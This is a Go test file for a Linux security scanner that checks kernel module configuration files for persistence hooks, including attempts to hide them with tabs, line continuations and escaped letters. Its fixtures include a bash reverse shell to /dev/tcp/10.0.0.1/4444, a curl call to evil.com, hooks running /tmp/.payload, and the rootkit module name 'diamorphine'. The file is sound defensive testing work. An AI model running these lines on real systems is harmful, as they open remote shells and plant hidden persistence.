/*
©AngelaMos | 2026
kernel_test.go

Tests for the kernel module scanner

Tests:
  A hook that runs /bin/sh or a program in a temp directory is found
  Tabs, continued lines and escaped letters do not hide it
  Blocked modules and the stock hook for iwlwifi give no finding
  Every module of a list is a finding, however its lines end
  All directories are read, and a list with two names only once
  containsShellCommand finds /bin/bash, a network tool and inline Python

Connects to:
  kernel.go, helpers.go - the code under test
  helpers_test.go - plants the files and compares the findings
*/

package scanner

import (
	"slices"
	"testing"
)

func TestKernelScanner_SuspiciousModprobe(t *testing.T) {
	assertFixture(
		t, &KernelScanner{}, "/etc/modprobe.d/usb-storage.conf",
		"kernel/suspicious.conf",
		"HIGH Module install hook runs shell command",
	)
}

func TestKernelScanner_ModuleHooks(t *testing.T) {
	const (
		install = "HIGH Module install hook runs shell command"
		remove  = "HIGH Module remove hook runs shell command"
	)

	tests := []struct {
		name    string
		content string
		want    []string
	}{
		{
			name:    "program in a temp directory",
			content: "install bluetooth /tmp/.payload\n",
			want:    []string{install},
		},
		{
			name: "reverse shell through a bare shell name",
			content: "install bluetooth " +
				"bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'\n",
			want: []string{
				"CRITICAL Module install hook runs shell command",
			},
		},
		{
			name:    "shell that starts an unremarkable program",
			content: "install bluetooth /bin/sh -c '/opt/agent &'\n",
			want:    []string{install},
		},
		{
			name: "tabs between the fields",
			content: "install\tbluetooth\t" +
				"/bin/bash -c '/tmp/.payload &'\n",
			want: []string{install},
		},
		{
			name: "command on a continuation line",
			content: "install bluetooth \\\n" +
				"  /bin/bash -c '/tmp/.payload &'\n",
			want: []string{install},
		},
		{
			name:    "directive name split by a continuation",
			content: "inst\\\nall bluetooth /tmp/.payload\n",
			want:    []string{install},
		},
		{
			name:    "directive name with an escaped letter",
			content: "i\\nstall bluetooth /tmp/.payload\n",
			want:    []string{install},
		},
		{
			name: "escaped backslash does not continue a line",
			content: "blacklist nouveau \\\\\n" +
				"install bluetooth /tmp/.payload\n",
			want: []string{install},
		},
		{
			name: "payload chained after modprobe",
			content: "install bluetooth /sbin/modprobe " +
				"--ignore-install bluetooth; /tmp/.payload\n",
			want: []string{install},
		},
		{
			name:    "remove hook",
			content: "remove bluetooth /tmp/.payload\n",
			want:    []string{remove},
		},
		{
			name: "commented hook stays a comment when continued",
			content: "# disabled \\\n" +
				"install bluetooth /tmp/.payload\n",
		},
		{
			name: "modules blocked with a no-op command",
			content: "install dccp /bin/true\n" +
				"install pcspkr /bin/false\n",
		},
		{
			name: "stock wireless remove hook",
			content: "remove iwlwifi \\\n" +
				"(/sbin/lsmod | grep -o -e ^iwlmvm -e ^iwldvm " +
				"| xargs /sbin/rmmod) \\\n" +
				"&& /sbin/modprobe -r mac80211\n",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(
				t, tree, "/etc/modprobe.d/x.conf", tt.content,
			)

			assertTitles(
				t, scanTree(t, &KernelScanner{}, tree), tt.want...,
			)
		})
	}
}

func TestKernelScanner_EveryDirectory(t *testing.T) {
	kinds := map[string]struct{ content, want string }{
		"/modules-load.d/x.conf": {
			"diamorphine\n", "INFO Kernel module loaded at boot",
		},
		"/modprobe.d/x.conf": {
			"install bluetooth /tmp/.payload\n",
			"HIGH Module install hook runs shell command",
		},
	}

	for file, kind := range kinds {
		for _, dir := range []string{
			"/etc", "/run", "/usr/local/lib", "/usr/lib", "/lib",
		} {
			t.Run(dir+file, func(t *testing.T) {
				tree := t.TempDir()
				plantFile(t, tree, dir+file, kind.content)

				assertTitles(
					t, scanTree(t, &KernelScanner{}, tree), kind.want,
				)
			})
		}

		t.Run("two names for "+file, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(t, tree, "/usr/lib"+file, kind.content)
			plantLink(t, tree, "/lib", "usr/lib")

			assertTitles(
				t, scanTree(t, &KernelScanner{}, tree), kind.want,
			)
		})
	}
}

func TestKernelScanner_ModulesFileUnderTwoNames(t *testing.T) {
	const modules = "/etc/modules"

	tree := t.TempDir()
	plantFile(t, tree, modules, "loop\n")
	plantLink(
		t, tree, "/etc/modules-load.d/modules.conf", "../modules",
	)

	findings := scanTree(t, &KernelScanner{}, tree)
	assertTitles(t, findings, "INFO Kernel module loaded at boot")
	if len(findings) == 1 && findings[0].Path != modules {
		t.Errorf("path = %q, want %q", findings[0].Path, modules)
	}
}

func TestKernelScanner_CleanModules(t *testing.T) {
	tree := t.TempDir()
	plantFile(
		t, tree, "/etc/modprobe.d/clean.conf",
		"# Clean module config\n"+
			"options snd_hda_intel power_save=1\n"+
			"blacklist nouveau\n",
	)

	assertTitles(t, scanTree(t, &KernelScanner{}, tree))
}

func TestKernelScanner_ModulesFile(t *testing.T) {
	for content, want := range map[string][]string{
		"# /etc/modules\nlp\n  loop\n": {"lp", "loop"},
		"; comment\n\nloop\n":          {"loop"},
		"# comment\rdiamorphine\r":     {"diamorphine"},
		"# comment\x00diamorphine\n":   {"diamorphine"},
	} {
		t.Run(content, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(t, tree, "/etc/modules", content)

			var got []string
			for _, f := range scanTree(t, &KernelScanner{}, tree) {
				got = append(got, f.Evidence)
			}
			if !slices.Equal(got, want) {
				t.Errorf("modules = %q, want %q", got, want)
			}
		})
	}
}

func TestContainsShellCommand(t *testing.T) {
	tests := []struct {
		name string
		line string
		want bool
	}{
		{
			name: "bash path",
			line: "install usb-storage /bin/bash -c 'echo test'",
			want: true,
		},
		{
			name: "network tool",
			line: "install fake curl http://evil.com",
			want: true,
		},
		{
			name: "clean modprobe",
			line: "install pcspkr /bin/true",
			want: false,
		},
		{
			name: "python script",
			line: "install mod python3 -c 'import os'",
			want: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := containsShellCommand(tt.line)
			if got != tt.want {
				t.Errorf(
					"containsShellCommand(%q) = %v, want %v",
					tt.line, got, tt.want,
				)
			}
		})
	}
}
